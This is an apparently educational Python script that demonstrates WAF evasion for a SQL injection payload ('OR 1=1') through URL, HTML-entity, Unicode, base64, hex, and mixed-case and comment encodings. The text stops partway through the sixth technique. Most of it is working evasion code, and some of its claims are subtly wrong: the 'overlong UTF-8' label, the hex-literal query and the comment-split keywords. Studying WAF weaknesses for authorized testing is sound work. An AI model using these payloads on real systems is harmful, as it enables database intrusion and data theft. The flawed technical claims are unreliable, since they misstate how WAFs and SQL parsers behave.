"""
Today I Learned Example: Bypassing WAFs via Character Encoding
Date: 2026-12-14
"""

# Educational Script: Bypassing WAFs via Character Encoding
# =============================================================
# PURPOSE: Demonstrates how Web Application Firewalls (WAFs) can be
# bypassed using various character encoding techniques. This knowledge
# is essential for security professionals performing penetration testing
# and for developers who build WAF rules to understand their weaknesses.
#
# WHEN TO USE: During authorized penetration tests, WAF rule validation,
# and security research to identify encoding blind spots in WAF configurations.
#
# BEST PRACTICES:
# - Only use on systems you own or have explicit written permission to test
# - Document all findings and report to the appropriate security team
# - Use this knowledge to IMPROVE defenses, not to attack systems
# - Always follow responsible disclosure practices

import urllib.parse
import html
import base64
import codecs

# --- Demonstration payload (SQL Injection pattern for educational purposes) ---
# In a real WAF bypass test, this represents a payload a WAF might block
PAYLOAD = "SELECT * FROM users WHERE id=1 OR 1=1"

print("=" * 65)
print("WAF Bypass via Character Encoding - Educational Demonstration")
print("=" * 65)
print(f"\n[*] Original Payload:\n    {PAYLOAD}\n")

# --- Technique 1: URL Encoding ---
# WAFs often inspect raw HTTP parameters but may miss double-encoded values.
# Single URL encoding is usually caught; double encoding exploits WAFs that
# decode only once before pattern matching.
url_encoded = urllib.parse.quote(PAYLOAD)
double_url_encoded = urllib.parse.quote(url_encoded)  # Encode the already-encoded string

print("[1] URL Encoding:")
print(f"    Single : {url_encoded}")
print(f"    Double : {double_url_encoded}\n")

# --- Technique 2: HTML Entity Encoding ---
# Some WAFs operate at the HTML layer. HTML entities like &#83; (S) or
# &amp; may pass through WAF inspection but get decoded by the browser/parser.
html_encoded = html.escape(PAYLOAD)
# Manual numeric HTML entity encoding for deeper evasion
numeric_entities = "".join(f"&#{ord(c)};" for c in PAYLOAD)

print("[2] HTML Entity Encoding:")
print(f"    Named   : {html_encoded}")
print(f"    Numeric : {numeric_entities}\n")

# --- Technique 3: Unicode / UTF-8 Overlong Encoding ---
# Some WAFs normalize ASCII but miss Unicode representations of the same chars.
# \u0053 == 'S', \u0045 == 'E', etc. Browsers and SQL parsers may accept these.
unicode_encoded = PAYLOAD.encode("unicode_escape").decode("ascii")
# Hex Unicode format (\uXXXX) for each character
hex_unicode = "".join(f"\\u{ord(c):04x}" for c in PAYLOAD)

print("[3] Unicode Encoding:")
print(f"    Escape  : {unicode_encoded}")
print(f"    Hex     : {hex_unicode}\n")

# --- Technique 4: Base64 Encoding ---
# Some injection points (e.g., JSON APIs, XML fields) accept base64 data.
# A WAF scanning raw parameter values won't see the SQL if it's base64-encoded
# and decoded server-side before being used in a query.
b64_encoded = base64.b64encode(PAYLOAD.encode()).decode()
b64_decoded_check = base64.b64decode(b64_encoded).decode()  # Verify round-trip

print("[4] Base64 Encoding:")
print(f"    Encoded : {b64_encoded}")
print(f"    Decoded : {b64_decoded_check}\n")

# --- Technique 5: Hex Encoding ---
# SQL databases (MySQL, MSSQL) accept hex-encoded strings directly.
# e.g., 0x53454c454354 == 'SELECT' in MySQL. WAFs checking for the keyword
# 'SELECT' in plaintext will miss the hex representation.
hex_encoded = PAYLOAD.encode().hex()
hex_prefixed = "0x" + hex_encoded  # MySQL-style hex literal

print("[5] Hex Encoding (SQL context):")
print(f"    Raw Hex : {hex_encoded}")
print(f"    MySQL   : {hex_prefixed}\n")

# --- Technique 6: Mixed Case + Comment Injection ---
# Simple keyword-based WAFs are case-sensitive or miss SQL comment breaks.
# MySQL treats /**/ as whitespace; alternating case defeats naive regex rules.
mixed_case = "SeLeCt * FrOm users WhErE id=1 Or 1=1"
comment_injected = "SE/**/LECT/**/ * FR/**/OM users WH/**/ERE id=1 O/**/R 1=1"

print("[6] Mixed Case + SQL Comment Injection:")
